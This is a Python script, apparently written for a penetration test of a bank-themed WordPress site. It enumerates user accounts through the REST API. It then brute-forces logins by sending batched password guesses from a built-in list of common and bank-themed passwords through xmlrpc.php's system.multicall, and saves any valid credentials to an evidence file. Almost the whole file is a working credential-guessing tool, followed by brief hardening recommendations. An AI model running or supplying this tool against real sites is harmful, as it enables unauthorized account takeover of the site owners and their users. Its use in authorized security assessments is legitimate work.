#!/usr/bin/env python3
"""WordPress xmlrpc.php multicall brute force - Authorized Assessment"""
import requests, urllib3, time, xml.etree.ElementTree as ET
from datetime import datetime
urllib3.disable_warnings()

BASE = "https://vulnerable.bank.in"
XMLRPC = f"{BASE}/xmlrpc.php"
USERS_EP = f"{BASE}/wp-json/wp/v2/users"
EVD = "evidence/27_wordpress_brute.txt"
PASSWORDS = [
    "admin","password","123456","admin123","password123","vulnerable","bankname123",
    "Vulnerable@123","vulnerablebank","VulnerableBank","bank123","Bank@123","welcome",
    "Welcome1","Welcome@1","test","test123","admin@123","P@ssw0rd","Pass@123",
    "qwerty","12345678","admin1234","letmein","changeme","wordpress","wp-admin",
    "bankname2024","bankname2025","bankname2026","Vulnerable@2024","Vulnerable@2025",
    "Vulnerable@2026","Bank@2024","bank2024"
]
sess = requests.Session()
sess.verify = False
lines = []
def log(m):
    lines.append(m); print(m)

# Phase 1: Enumerate users
log("="*80)
log("EVIDENCE #27 - WORDPRESS XMLRPC BRUTE FORCE")
log("="*80)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {BASE}")
log(f"Passwords: {len(PASSWORDS)}")
log("")
log("[PHASE 1] User Enumeration via REST API")
log("-"*60)
users = []
try:
    r = sess.get(USERS_EP, timeout=15)
    log(f"  GET {USERS_EP} -> HTTP {r.status_code}")
    if r.status_code == 200:
        for u in r.json():
            slug = u.get("slug","")
            name = u.get("name","")
            uid = u.get("id","")
            users.append(slug)
            log(f"  [+] id={uid} slug={slug!r} name={name!r}")
    else:
        log(f"  [-] Response: {r.text[:200]}")
except Exception as e:
    log(f"  [!] Error: {e}")

if not users:
    users = ["admin","administrator"]
    log(f"  Using defaults: {users}")
log(f"\n  => {len(users)} users found: {', '.join(users)}\n")

# Phase 2: Check xmlrpc availability
log("[PHASE 2] XMLRPC Multicall Brute Force")
log("-"*60)
try:
    r = sess.post(XMLRPC, data='<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>', timeout=15)
    log(f"  listMethods -> HTTP {r.status_code}")
    if "system.multicall" in r.text:
        log("  [+] system.multicall AVAILABLE")
    else:
        log(f"  [-] multicall not in response (first 300): {r.text[:300]}")
except Exception as e:
    log(f"  [!] Error: {e}")
log("")

valid = []
total = 0
for user in users:
    log(f"  --- Testing user: {user} ---")
    for i in range(0, len(PASSWORDS), 5):
        batch = PASSWORDS[i:i+5]
        calls = ""
        for pw in batch:
            calls += (
                '<value><struct>'
                '<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>'
                '<member><name>params</name><value><array><data>'
                f'<value><string>{user}</string></value>'
                f'<value><string>{pw}</string></value>'
                '</data></array></value></member>'
                '</struct></value>'
            )
        xml = f'<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>{calls}</data></array></value></param></params></methodCall>'
        try:
            r = sess.post(XMLRPC, data=xml.encode(), timeout=15)
            total += len(batch)
            if r.status_code == 200:
                try:
                    root = ET.fromstring(r.text)
                    vals = root.findall(".//params/param/value/array/data/value")
                    for idx, val in enumerate(vals):
                        pw = batch[idx] if idx < len(batch) else "?"
                        fault = val.find(".//struct/member[name='faultCode']")
                        if fault is not None:
                            fs = val.find(".//struct/member[name='faultString']/value")
                            ft = "".join(fs.itertext()).strip() if fs is not None else ""
                            log(f"    [-] {user}:{pw} -> {ft[:80]}")
                        else:
                            arr = val.find(".//array")
                            if arr is not None and arr.findall(".//struct"):
                                log(f"    [+] VALID: {user}:{pw} -> AUTHENTICATED!")
                                valid.append((user, pw))
                            else:
                                log(f"    [-] {user}:{pw} -> empty/unknown")
                except ET.ParseError as e:
                    log(f"    [!] XML parse error: {e}")
            elif r.status_code == 403:
                log(f"    [!] 403 BLOCKED (WAF?) for batch {batch}")
            else:
                log(f"    [!] HTTP {r.status_code}: {r.text[:200]}")
        except Exception as e:
            total += len(batch)
            log(f"    [!] Error: {e}")
        time.sleep(0.5)
    log("")

log("="*80)
log("SUMMARY")
log("="*80)
log(f"Users tested: {len(users)}")
log(f"Total attempts: {total}")
log(f"Valid credentials: {len(valid)}")
if valid:
    log("\n[!!!] VALID CREDENTIALS FOUND:")
    for u, p in valid:
        log(f"  {u}:{p}")
else:
    log("\n[-] No valid credentials found with tested password list.")
log("\nRecommendations:")
log("  1. Disable xmlrpc.php or block system.multicall")
log("  2. Disable REST API user enumeration")
log("  3. Implement account lockout/MFA")
log("="*80)

with open(EVD, "w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
